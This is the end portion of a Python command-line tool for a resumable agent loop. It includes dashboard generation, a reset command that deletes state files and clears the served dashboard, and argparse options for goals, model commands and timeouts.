<h2>Memory</h2><table>{mem}</table>
<h2>Journal</h2>{feed}
"""
    return doc


def cmd_dashboard(args) -> int:
    path = Path(args.state)
    if not path.exists():
        print(f"no state at {path}")
        return 1
    out = Path(args.out) if getattr(args, "out", None) else path.with_name("dashboard.html")
    write_dashboard(State.load(path), out)
    print(f"wrote {out}")
    return 0


def cmd_reset(args) -> int:
    path = Path(args.state)
    for p in (path, path.with_name("journal.jsonl"), path.with_name("dashboard.html")):
        if p.exists():
            p.unlink()
            print(f"removed {p}")
    # A reset must also clear the SERVED dashboard: otherwise the page the
    # user opens after a reset keeps claiming the wiped run is live. If a
    # served file exists, write an explicit "no active run" view into it.
    served = find_served_dashboard(path)
    if served is not None:
        write_dashboard(State(goal="(no active run)", status="idle"), served)
        print(f"cleared served dashboard -> {served}")
    return 0


# ---------------------------------------------------------------------------
def main(argv=None) -> int:
    argv = list(sys.argv[1:] if argv is None else argv)
    if not argv or argv[0] not in {"run", "status", "dashboard", "reset"}:
        argv = ["run"] + argv

    p = argparse.ArgumentParser(description="A persistent, resumable agent loop.")
    sub = p.add_subparsers(dest="command", required=True)

    for name in ("run", "status", "dashboard", "reset"):
        sp = sub.add_parser(name)
        sp.add_argument("--state", default=".agent/state.json",
                        help="where the agent's brain lives (default: .agent/state.json)")
        if name == "dashboard":
            sp.add_argument("--out", metavar="PATH",
                            help="write the dashboard here instead of next to the"
                                 " state file (e.g. pages/agent-dashboard.html)."
                                 " `run` refreshes the discovered path on exit.")
        if name == "run":
            sp.add_argument("--goal", help="what the agent is trying to achieve")
            sp.add_argument("--plan", help="initial steps, separated by ';;'")
            sp.add_argument("--cmd", help="shell command that reads the context on "
                                          "stdin and prints a JSON decision")
            sp.add_argument("--max-iterations", type=int, default=200)
            sp.add_argument("--max-failures", type=int, default=3,
                            help="consecutive model/parse failures before blocking")
            sp.add_argument("--timeout", type=int, default=180,
                            help="seconds to wait for the model command")
            sp.add_argument("--reset", action="store_true", help="start over")
            sp.add_argument("--dashboard-out", metavar="PATH",
                            help="refresh the served dashboard here on pause/exit "
                                 "(default: auto-discover pages/agent-dashboard.html)")
            sp.add_argument("--no-dashboard", action="store_true",
                            help="don't touch the served dashboard")
            sp.add_argument("--exec-timeout", type=int, default=EXEC_TIMEOUT,
                            help="seconds an `exec` command may run (default: 180)")

    args = p.parse_args(argv)
    return {"run": cmd_run, "status": cmd_status,
            "dashboard": cmd_dashboard, "reset": cmd_reset}[args.command](args)


if __name__ == "__main__":
    sys.exit(main())
